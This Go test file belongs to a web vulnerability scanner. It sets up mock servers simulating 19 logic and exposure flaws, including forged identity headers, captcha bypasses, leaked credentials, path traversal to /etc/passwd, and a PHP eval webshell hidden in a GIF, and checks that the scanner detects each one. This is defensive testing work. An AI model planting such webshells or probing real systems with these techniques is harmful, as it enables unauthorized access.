package scanner

import (
	"encoding/json"
	"net/http"
	"strings"
	"testing"
)

// 深度逻辑漏洞规则逐条验证（对照云端 219 条高危发现补全的 19 类）。

func TestRule_IdentityForgeHeader(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Header.Get("X-User-Id") != "" || r.Header.Get("X-Tenant-Id") != "" {
			w.Write([]byte(`{"success":true,"data":{"id":1,"name":"某公司","admin_phone":"135"}}`))
			return
		}
		w.WriteHeader(401)
		w.Write([]byte(`{"error":"unauthorized"}`))
	}, []LogicEndpoint{{URL: "BASE/api/tenants/current", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicIdentityForge) {
		t.Fatalf("身份头伪造未检出：%+v", fs)
	}
}

func TestRule_IdentityForgeCookie(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if c, _ := r.Cookie("users"); c != nil && c.Value != "" {
			w.Write([]byte(`{"id":0,"username":"admin","records":[{"id":1,"username":"a","phone":"138"}]}`))
			return
		}
		w.WriteHeader(401)
		w.Write([]byte(`{"error":"unauthorized"}`))
	}, []LogicEndpoint{{URL: "BASE/admin/Users/list.aspx", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicIdentityForge) {
		t.Fatalf("Cookie伪造未检出：%+v", fs)
	}
}

func TestRule_CaptchaTypeConfusion(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		var m map[string]any
		json.NewDecoder(r.Body).Decode(&m)
		if code, ok := m["code"]; ok {
			if _, isMap := code.(map[string]any); isMap {
				http.SetCookie(w, &http.Cookie{Name: "token", Value: "eyJ.fake.jwt"})
				w.Write([]byte(`{"success":true,"message":"登录成功"}`))
				return
			}
		}
		w.WriteHeader(400)
		w.Write([]byte(`{"error":"验证码不能为空"}`))
	}, []LogicEndpoint{{URL: "BASE/api/auth/smslogin", Method: "POST"}}, LogicOptions{})
	if !hasKind(fs, LogicCaptchaType) {
		t.Fatalf("验证码类型混淆未检出：%+v", fs)
	}
}

func TestRule_CaptchaClientCookie(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		r.ParseForm()
		pvc := r.FormValue("verifycode")
		cvc := ""
		if c, _ := r.Cookie("verifycode"); c != nil {
			cvc = c.Value
		}
		if pvc != "" && pvc == cvc {
			http.SetCookie(w, &http.Cookie{Name: "count", Value: "1"})
			w.Write([]byte(`{"ok":true}`))
			return
		}
		w.Write([]byte(`{"error":"验证码错误"}`))
	}, []LogicEndpoint{{URL: "BASE/m/message1.php", Method: "POST"}}, LogicOptions{})
	if !hasKind(fs, LogicCaptchaCookie) {
		t.Fatalf("验证码客户端Cookie未检出：%+v", fs)
	}
}

func TestRule_StaticCookieBypass(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		if c, _ := r.Cookie("t3_auth"); c != nil && c.Value == "statictoken123" {
			w.Header().Set("Content-Type", "application/json")
			w.Write([]byte(`{"id":1,"username":"admin","hostname":"ip-172-26-13-101","live":{"mode":"LIVE_REAL_MONEY"}}`))
			return
		}
		http.SetCookie(w, &http.Cookie{Name: "t3_auth", Value: "statictoken123"})
		w.WriteHeader(401)
		w.Write([]byte("Unauthorized"))
	}, []LogicEndpoint{{URL: "BASE/__gate", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicStaticCookie) {
		t.Fatalf("401静态Cookie未检出：%+v", fs)
	}
}

func TestRule_OpenRegistration(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.URL.Path == "/api/auth/register" && r.Method == "POST" {
			w.Write([]byte(`{"token":"5edb7f79","user":{"id":3,"username":"jw_probe_reg"}}`))
			return
		}
		w.WriteHeader(404)
	}, []LogicEndpoint{{URL: "BASE/", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicOpenRegister) {
		t.Fatalf("开放注册未检出：%+v", fs)
	}
}

func TestRule_OAuthCallback(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/login.php" && r.URL.Query().Get("code") != "" {
			http.SetCookie(w, &http.Cookie{Name: "USER", Value: "zuk008"})
			http.SetCookie(w, &http.Cookie{Name: "cnUSERID", Value: "token"})
			w.Write([]byte("<script>window.location='main.php';</script>"))
			return
		}
		w.Write([]byte("<html>登录页</html>"))
	}, []LogicEndpoint{{URL: "BASE/", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicOAuthBypass) {
		t.Fatalf("OAuth回调未检出：%+v", fs)
	}
}

func TestRule_SQLInterface(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.URL.Path == "/db/sql" && r.Method == "POST" {
			w.Write([]byte(`[[[{"a":1}]]]`))
			return
		}
		w.WriteHeader(404)
	}, []LogicEndpoint{{URL: "BASE/", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicSQLInterface) {
		t.Fatalf("未授权SQL接口未检出：%+v", fs)
	}
}

func TestRule_ObjectStorage(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		if r.URL.RawQuery != "" && r.URL.Path == "/" {
			w.Header().Set("Content-Type", "application/xml")
			w.Write([]byte(`<ListBucketResult><Name>bucket</Name><Contents><Key>file.pdf</Key></Contents></ListBucketResult>`))
			return
		}
		w.WriteHeader(404)
	}, []LogicEndpoint{{URL: "BASE/", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicObjectStorage) {
		t.Fatalf("对象存储匿名未检出：%+v", fs)
	}
}

func TestRule_SOAP(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		if _, ok := r.URL.Query()["wsdl"]; ok {
			w.Header().Set("Content-Type", "text/xml")
			// 2026-12-31 口径：SOAP 暴露需 WSDL 中含账号口令/公民信息等敏感内容才算漏洞。
			w.Write([]byte(`<wsdl:definitions xmlns:wsdl="http://schemas.xmlsoap.org/wsdl/"><wsdl:service name="HrService"/><wsdl:documentation>db password=HrPass#2025</wsdl:documentation></wsdl:definitions>`))
			return
		}
		w.WriteHeader(404)
	}, []LogicEndpoint{{URL: "BASE/services/HrService", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicSOAP) {
		t.Fatalf("SOAP未检出：%+v", fs)
	}
}

func TestRule_Actuator(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.URL.Path == "/actuator/env" {
			w.Write([]byte(`{"activeProfiles":["prod"],"propertySources":[{"properties":{"spring.datasource.password":{"value":"x"}}}]}`))
			return
		}
		w.WriteHeader(404)
	}, []LogicEndpoint{{URL: "BASE/", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicActuator) {
		t.Fatalf("Actuator未检出：%+v", fs)
	}
}

func TestRule_DirListing(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("<html><title>lab - /admin/Users/</title><pre><A HREF=\"/admin/\">[To Parent Directory]</A> <A HREF=\"Add.aspx\">Add.aspx</A></pre></html>"))
	}, []LogicEndpoint{{URL: "BASE/admin/Users", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicDirListing) {
		t.Fatalf("目录浏览未检出：%+v", fs)
	}
}

func TestRule_RuntimeLog(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/data/mysql_error_trace.inc" {
			w.Header().Set("Content-Type", "application/octet-stream")
			// 2026-12-31 口径：日志需含账号口令/公民信息才算漏洞；仅报错与库表名不算。
			w.Write([]byte("<?php exit(); /* Page: /sys/login.php Error: DedeCms 数据库连接失败 user=admin password=DbPass#2024 */ ?>"))
			return
		}
		w.WriteHeader(404)
	}, []LogicEndpoint{{URL: "BASE/", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicRuntimeLog) {
		t.Fatalf("运行日志未检出：%+v", fs)
	}
}

func TestRule_SourceLeak(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/octet-stream")
		w.Write([]byte("<?php\n$con = new mysqli(\"rm-xxx.mysql.rds.aliyuncs.com\", \"user\", \"PxxJm1W5\", \"db\");\n?>"))
	}, []LogicEndpoint{{URL: "BASE/admin/serve/php/config.php", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicSourceLeak) {
		t.Fatalf("源码泄露未检出：%+v", fs)
	}
}

func TestRule_Defacement(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("<html><body>正常</body></html><div style=\"overflow:hidden; height:1px; \"><a href=\"http://spam.example/\">spam</a></div>"))
	}, []LogicEndpoint{{URL: "BASE/defaced/index.html", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicDefacement) {
		t.Fatalf("暗链未检出：%+v", fs)
	}
}

func TestRule_Webshell(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/gif")
		w.Write([]byte("GIF89a....<?php @eval($_POST[\"x\"]); ?>"))
	}, []LogicEndpoint{{URL: "BASE/upload/shell.gif", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicWebshell) {
		t.Fatalf("Webshell未检出：%+v", fs)
	}
}

func TestRule_PwdChangeNoOld(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/admin/Users/updatePwd.aspx" {
			if r.Method == "POST" {
				w.Write([]byte("密码修改成功"))
				return
			}
			w.Write([]byte("<html><form><input name=\"txtPwd_New\"><input name=\"txtPwd_Agin\"></form></html>"))
			return
		}
		w.WriteHeader(404)
	}, []LogicEndpoint{{URL: "BASE/", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicPwdChangeNoOld) {
		t.Fatalf("改密无旧密码未检出：%+v", fs)
	}
}

func TestRule_UnauthWrite(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.URL.Path == "/api/system/operation" && r.Method == "POST" {
			w.Write([]byte(`{"code":500,"msg":"名称不能为空","isok":false}`))
			return
		}
		w.WriteHeader(404)
	}, []LogicEndpoint{{URL: "BASE/api/system/operation", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicUnauthWrite) {
		t.Fatalf("未授权写接口未检出：%+v", fs)
	}
}

func TestRule_LFI(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		l := r.URL.Query().Get("l")
		if l != "" && (contains(l, "../") || contains(l, "..%2f")) {
			if contains(l, "passwd") {
				w.Write([]byte("root:x:0:0:root:/root:/bin/bash"))
				return
			}
			w.WriteHeader(500)
			w.Write([]byte("include(/www/thinkphp/lang/" + l + ".php): failed to open stream"))
			return
		}
		w.Write([]byte("<html>首页</html>"))
	}, []LogicEndpoint{{URL: "BASE/index.php?l=zh", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicLFI) {
		t.Fatalf("LFI未检出：%+v", fs)
	}
}

func contains(s, sub string) bool { return strings.Contains(s, sub) }

func TestRule_AccountCreate(t *testing.T) {
	fs := runProbe(t, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.URL.Path == "/api/system/addUser" && r.Method == "POST" {
			w.Write([]byte(`{"code":200,"msg":"创建成功","success":true,"id":999,"username":"jw_probe_acct"}`))
			return
		}
		w.Write([]byte(`{"ok":true}`))
	}, []LogicEndpoint{{URL: "BASE/", Method: "GET"}}, LogicOptions{})
	if !hasKind(fs, LogicAccountCreate) {
		t.Fatalf("未授权创建账号未检出：%+v", fs)
	}
}
